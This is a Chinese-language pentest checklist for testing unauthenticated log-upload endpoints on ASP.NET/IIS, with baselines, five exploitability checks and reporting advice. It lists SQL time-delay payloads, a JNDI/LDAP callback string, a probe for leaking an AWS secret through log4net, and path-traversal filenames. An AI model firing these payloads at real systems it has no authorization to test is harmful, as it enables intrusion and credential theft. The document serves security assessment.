# 零鉴权日志上报接口：可利用性五路判定法

## 适用条件
- 形如 `POST /api/v1/log`、`/log/profileError`、`/error/report` 的客户端日志/错误上报端点；
- 无 Cookie/Token 即返回 `200 {"errcode":0}`，且非法 JSON 返回 400（证明 body 被真实反序列化，200 不是兜底路由）；
- 典型技术栈：ASP.NET WebAPI / IIS（判据：405 带 `Allow: POST`、404 文案 `No HTTP resource was found that matches the request URI`）。

## 先建立两条基线（必须，缺一就会误判）
1. **阳性基线**：`POST <endpoint>` + `{"probe":"x"}` → 200/13B/`{"errcode":0}`。
2. **阴性对照**：把 action 名改掉（`/logprobe_notexist`）→ 404 带 URI 回显；非法 JSON `not-json{{` → 400。两者共同证明「200 是业务成功」。

## 五路判定（按性价比排序）

### ① 读侧是否存在（最先做，决定这漏洞是不是"写而不读"）
- **action 级**：扫 40+ 读取名（list/query/read/get/tail/recent/latest/stream/export/dump/view/show/size/status/config），全 404 即无读取面。
- **controller 级 oracle**：`GET /api/v1/<name>`，404=不存在，405(带 Allow)=存在仅 POST，500/401/200=存在。
  扫 logs/logger/logging/applog/error/errors/errorlog/exception/monitor/trace/diagnostics/audit/events/syslog/telemetry/metrics/logviewer/logquery/logreader。
  **必须配随机名阴性对照**（3 个随机串应全 404），否则会把 CDN/Spa 兜底当成"存在"。

### ② 写入标记能否被任何业务面回读
- 写唯一 marker（如 `ZQ3251MARKER<随机>`），然后到**所有已知的读取面**去找：
  - 业务搜索接口（本例 `/api/v1/search?q=<marker>&lang=<L>`，`L` 要穷举 `en`/`zh`/`en,*`/`*`/`all-*`/`en,log*`/`*,log*,logs*`）；
  - 运维状态页（`/status` 这类实时日志端点）；
  - 对象存储 / CDN 的 log 前缀（多为 403 AccessDenied）。
- 判据：`total_count=0` 且 marker 不出现 → 写入**不可回读**。注意搜索接口若索引模板是 `all-<lang>`，用 `log*` 之类猜索引名会全部返回空且**不报 index_not_found**，别把它当"存在空索引"。

### ③ 延时注入（日志设施通常会拼 SQL/ES query）
- 6 组载荷 × 17 个字段名，各跑 4 次取 min/median：`';WAITFOR DELAY '0:0:5'--`、`' OR SLEEP(5)-- `、`';select pg_sleep(5);--`、`1;WAITFOR DELAY '0:0:5'`、嵌套对象内的载荷。
- 判据：median 与 baseline 差异 < 0.1s → 无 SQL/命令执行。**必须比 baseline**，否则 0.5s 的固定响应时间会被误读成"慢"。

### ④ 服务端回连（SSRF / JNDI / XXE）
- 在本机起一个 HTTP 回调（绑 0.0.0.0 + 自测 200）与一个裸 TCP 监听（1389/4444）；
- 把回调地址灌进 `url/Url/RequestUrl/Endpoint` 与 `Referer/X-Forwarded-For/X-Original-URL`，再试 `${jndi:ldap://...}`、`log4net:${env:AWS_SECRET_ACCESS_KEY}`；
- 判据：监听侧 0 外部命中 → 无回连。**务必区分**"接口 200"与"真的发出请求"——日志上报类接口对任何字符串都 200。

### ⑤ 落盘 / 任意文件写
- query 参数 `path/file/name/type/dir` 逐个塞 `../../x.aspx`，看响应是否有差异；
- 路由尾塞 `/profileError/x.aspx` → 200，但立刻 `GET` 同路径：若返回 405/302 到 `/error/404?aspxerrorpath=`，说明**只是路由参数不落盘**；
- multipart 5 种文件名（明文相对、`../`、`..\`、绝对路径、普通后缀）；本例 formatter 直接 500|92B（固定错误响应）→ 不接受文件上传；
- 兜底：`/logs/`、`/LogFiles/`、`/App_Data/logs/`、`/logs/<日期>.log` 等 12 条路径，全 302/404 即无日志目录暴露。

## 常见误判与坑
1. **把 500 当"注入成功"**：`Content-Type: text/plain` 或 multipart 触发的 500 常是 formatter 崩溃，响应固定 92B，`Accept`/`X-Requested-With` 换 5 次都不吐堆栈 → 无信息泄露。
2. **把"200 全字段接受"当强类型缺失漏洞**：真正有价值的不是"字段随便传"，而是**有没有一条路径把它变成可回读/可执行**。
3. **body 上限的判断层级**：29,999,999B 200、33,554,430B 413，这是 IIS `maxAllowedContentLength`（约 30MB）而非应用逻辑，"不限量"结论要写成"仅受 IIS 级限制"。
4. **CDN 与源站不是同一策略**：本例 www 被 CloudFront 403/919B 拦，源站与 Amplify 镜像（`<branch>.<id>.amplifyapp.com`）均 200 → 任何只挂在 CDN 的缓解都无效，报漏洞要同时给多信道。

## 交付口径
全阴性时**不要**登记 webshell、不要建隧道（没有立足点）；按「写而不读 + 存储/成本放大 + 顺带内部拓扑泄露」定 low，并写清：
- 实测数字（req/s、MB/s、折算 GB/天、body 上限的精确阈值）；
- 每条证否的**具体命令与回显**；
- **证伪条件**（如"若任一读取 action 返回非 404，或 marker 在搜索/状态页命中，则本结论不成立"）。